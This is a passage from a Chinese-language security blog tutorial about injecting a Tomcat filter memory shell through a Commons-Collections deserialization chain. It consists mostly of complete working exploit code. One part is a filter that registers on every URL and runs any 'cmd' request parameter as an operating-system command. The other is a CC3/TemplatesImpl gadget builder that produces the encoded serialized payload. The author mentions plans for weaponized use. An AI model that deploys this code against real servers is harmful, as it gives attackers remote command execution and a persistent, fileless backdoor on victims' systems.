            ApplicationContext applicationContext2 = (ApplicationContext) appContextField.get(servletContext);
            java.lang.reflect.Field standardContextField = applicationContext.getClass().getDeclaredField("context");
            standardContextField.setAccessible(true);
            StandardContext standardContext = (StandardContext) standardContextField.get(applicationContext2);

            Filtermemshell filter=new Filtermemshell();
            String name="shellfilter";

            FilterDef filterDef = new FilterDef();
            filterDef.setFilter(filter);
            filterDef.setFilterName(name);
            filterDef.setFilterClass(filter.getClass().getName());
            standardContext.addFilterDef(filterDef);

            FilterMap filterMap=new FilterMap();
            filterMap.addURLPattern("/*");
            filterMap.setFilterName(name);
            filterMap.setDispatcher(DispatcherType.REQUEST.name());
            standardContext.addFilterMapBefore(filterMap);

            java.lang.reflect.Field configsField=standardContext.getClass().getDeclaredField("filterConfigs");
            configsField.setAccessible(true);
            java.util.Map filterconfigs=(java.util.Map)configsField.get(standardContext);

            java.lang.reflect.Constructor constructor=ApplicationFilterConfig.class.getDeclaredConstructor(org.apache.catalina.Context.class, FilterDef.class);
            constructor.setAccessible(true);
            ApplicationFilterConfig filterConfig=(ApplicationFilterConfig) constructor.newInstance(standardContext,filterDef);
            filterconfigs.put(name, filterConfig);

        }catch (Exception e){
            e.printStackTrace();
        }

    }

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
        String cmd = request.getParameter("cmd");
        PrintWriter writer = response.getWriter();
        if (cmd != null) {
            try {
                InputStream in = Runtime.getRuntime().exec(cmd).getInputStream();
                //将命令执行结果写入扫描器并读取所有输入
                java.util.Scanner scanner = new java.util.Scanner(in).useDelimiter("\\A");
                String result = scanner.hasNext()?scanner.next():"";
                scanner.close();
                writer.write(result);
                writer.flush();
                writer.close();

            } catch (Exception e){
                e.printStackTrace();
            }
            chain.doFilter(request, response);

        }

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void init(FilterConfig filterConfig) throws ServletException {

    }

    @Override
    public void destroy() {

    }
}
```

然后将上面这块的字节码塞入 TemplatesImpl 的 bytes 中，用于最后的 defineClass 进行字节码加载

```java
package org.New;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import java.net.URLEncoder;
import javax.xml.transform.Templates;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class CC3Re0 {

    public static void main(String[] args) throws  Exception {

        TemplatesImpl templates=new TemplatesImpl();
        Class tc=templates.getClass();

        Field nameFiled=tc.getDeclaredField("_name");
        nameFiled.setAccessible(true);
        nameFiled.set(templates,"aaa");

        byte[] bytes= Files.readAllBytes(Paths.get("H://javasecurity/CC1/untitled/target/classes/org/New/shellfilter/Filtermemshell.class"));

        Field bytecodesField=tc.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);
        byte[] code= bytes;
        byte[][] codes={code};
        bytecodesField.set(templates,codes);

        Field tfactoryField = tc.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates,new TransformerFactoryImpl());

        InstantiateTransformer instantiateTransformer=new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates});

        Transformer[] transformer=new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                instantiateTransformer
        };

        ChainedTransformer chainedTransformer =new ChainedTransformer(transformer);
        HashMap<Object,Object> map=new HashMap<>();
        Map<Object,Object> lazymap = LazyMap.decorate(map, new ConstantTransformer(1));

        TiedMapEntry tiedMapeEntry=new TiedMapEntry(lazymap,"aaa");

        HashMap<Object,Object> hashMap= new HashMap<>();
        hashMap.put(tiedMapeEntry,"bbb");
        lazymap.remove("aaa");

        Class c=LazyMap.class;
        Field factoryField=c.getDeclaredField("factory");
        factoryField.setAccessible(true);
        factoryField.set(lazymap,chainedTransformer);

        ByteArrayOutputStream byteArrayOutputStream=Serial(hashMap);
        String payload= Base64Encode(byteArrayOutputStream);
        //本地反序列化测试
//        byte[] bytes2= Base64.getDecoder().decode(payload);
//        ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(bytes2));
//        in.readObject();
//        in.close();
    }

    private static ByteArrayOutputStream Serial(Map hashMap) throws Exception{
        ByteArrayOutputStream bs = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bs);
        out.writeObject(hashMap);

        return bs;
    }
    private static String Base64Encode(ByteArrayOutputStream bs){
        byte[] encode = Base64.getEncoder().encode(bs.toByteArray());
        String s = new String(encode);
        System.out.println(URLEncoder.encode(s));
        System.out.println(s.length());
        return s;
    }
}
```

单论整体的获取下来，总结 14000 多字节的 payload

![image.png](./images/22.webp)

很恐怖啊，所以后续的武器化利用时我会和 yyjccc 师傅讨论一下这一点。但这篇理论基础就到这了，希望能够帮到师傅们解决一些问题

# 参考

<https://goodapple.top/archives/1355>
<https://boogipop.com/2023/03/02/Tomcat%E5%86%85%E5%AD%98%E9%A9%AC%E5%9B%9E%E6%98%BE%E6%8A%80%E6%9C%AF/#%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%89%93%E5%85%A5Servlet%E5%86%85%E5%AD%98%E9%A9%AC>
两位师傅的文章主要是用来对比 POC 以及大致思路的一个构造，文章逻辑和细节可能不太相同，但还是膜了（
